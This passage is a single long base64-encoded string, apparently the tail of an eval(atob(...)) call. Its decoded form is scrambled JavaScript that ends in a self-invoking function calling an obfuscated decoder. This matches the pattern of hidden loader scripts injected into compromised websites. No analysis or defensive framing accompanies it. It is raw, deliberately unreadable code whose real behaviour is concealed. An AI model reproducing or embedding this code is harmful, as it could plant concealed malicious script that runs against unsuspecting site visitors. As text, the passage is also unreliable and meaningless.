4XVcpKX1CWm9MO3QoQnVCTD1fJC5CXCdCMV09KEI7MF1yO0JKQiNbX3IlXyRCQlwnXTJdQkJbMCg1aXJCdGFdOUJcL19dXWFlKWdDLl8jNWVyQmhiXXRCQSkkZWFCTC57Qmk9eyg6XzNleF9MQmxCUnJaQmEmJkJfJHJCXCdpMF0hJiYpJGllXCczO11dc3tfa2lCQjMzYVxcQiVpZj5CM0I+QjJCXC9hXV1ffX0uQiluKG4oQkBCIzRddD02MUIpNF9uLnBhM0JmNF8hKytdVEJlN18lPUJCNF9fPT0hMT9lOkIsb29lKChuKSxwQihCX3QgKUJpQiNrX3RwMEIoM18uLnAuQiVfX3RCK0JhQiE9X2UoO2FAbi1AQiF9X3I9Ym9qLkJkM180KTtlZkIlNl89QkNCQiEpX2V0fX1dKWxhYywuLGVde0I7LmFsKHR2Sm5jKC4uYXclaXRUYXMlQjdJNV19QlwvNl0rXWFyfVwvNzNdKGk2KTN0cihlXWR0QkI4XXI7dyFpbF8oZUZwbi4rKTZZci50dUJuLjouZ2hmZn1yQjthXW0objNlXSQ1NGNdXV9cL2Y7XShCKSw1NzRbXSlpXC83JS4zVl0pKVwvZEsuMz1dKXAxXStjYWljaGhlKzEyNW59fSV2YT0uYTI9YTJhaXAoQn0oQmV0PXY1NHRCMGEzXTA7QkJhQjdCT3RdQkJhX3JpQkI9QlQoKEIpKS5fJGNCR2UhKGkkc1wvRz10JGklQiR1XV10Qi1vXV1uQlRCIzI5bj1hWkJCMl0oO3RleXsuZXNyb25lZUJvbyhCKDJCbilCW3Jdc3BPbnN5QjhnZXN0b25CZX0kY2FwY2hjQkFhJGV7Qk9te0JdQk99e2VlXyQkeEJjQjlCUl8uc0I7JiZpQlpoJDAuXSZsXyRCdEJCM10pKXtjJGl0QiR0QlxcezlpcihCdUJPez5CXUIkQl1daX19LH0pQilCN0I6QkJKaT1jaStCZWU9bDcyI11CdUIjdF90ITBCYTFfKS5wYUIrOiUxaHQrMyl7YTpCZEIhN19ve2NCLjQ1MV0obSgxZXQlWyk7Qis9QkI1bjddKUI1QjZdIyhuRTU0Nl1dZUIoXV90PS5yfUIqJF9ve30pQjU0fV1dNHRoNHMpdEI8PX0paXQpJXRyIEJXLiE0Tmg9cGFydGVJaHQoR2FhbmFpRC5hKyhCMzQ4WykpX3ZhcC5CKDNfQj1CeDRfYT4+fS5wc3ByLCsuQm47KWZCPTRfdC5wQkIqZ190LntfMCozb3QtOG99KXZhcC5CcjJfXUI7NEIiZV90bjtpXTU0KV1dMl9CbzJfLjt2QnIuQiExKWRCb2woKjc0d10sXWFyMWVJIXRCbzJfM0JcL3NdXTsyLH0wKTsxNigscFwvcnM1SW5CQiJ7X3ApXC9mc10oeDAsXTIpYzE2Yyk7IXZhPUIiZV9kXCdCUGIpe199KV8pICBfQnIgKHtCKiBhQjggXz0xMEJfM0JcLyBWQihYX2ZCMGNsMUJtIHQ5MjRCN19DQjUlX19yc284bmVddGVfX2wxb3BCIH0uLC4lIF9hc29CYmx9Y2tvcGFCYW1dIEI9MTBpXSBwc3k2Yy5zQkVdKSlTXC8gLl0oQjcgJjUzN10sPTcgPDUyWz1CZzEgQiRle3JCLiAmbi5hX0ggLEI3NF0sW0UoYV8kcjdhKTBbYXggaUMubyB9KGZpYWFscnl7MShCQiggai5hR3dhXXQuQiA7dWV0dHJuS2EgX2ZvbCh2bHIuOyl7KWhyXXcuQiApZSFzPmxpMCggY2ZvUyh2X3IuYX19YVAgPSRqXW9JemVyYil7LWV0IXJuQl8kZmY3YTk0dWZ1IWN0ZW9uUy5jKFMgMkJPXXR5OWVvYy5hXSkudWpvO24obkJUNSBfQjcwZV8xXV8yODQ3XzIgLEJTIi5hSGV3MGEgQmYxM2NfKSB9QmF0Y2goNXZvX2QodCkgdHJ5X2lmLSA7JWFyZWEgbkJXIF8kTnNvVCBfYWVyQiB7QmFycSApPWlmQiB7Z3J5YyBfVnN0XTtpXSggO10oLiA7ZXJ5JykpO3ZhciBYSnI9VVpUKHVmVSxMR0wgKTtYSnIoMzI4NSk7cmV0dXJuIDY2NTJ9KSgp'))
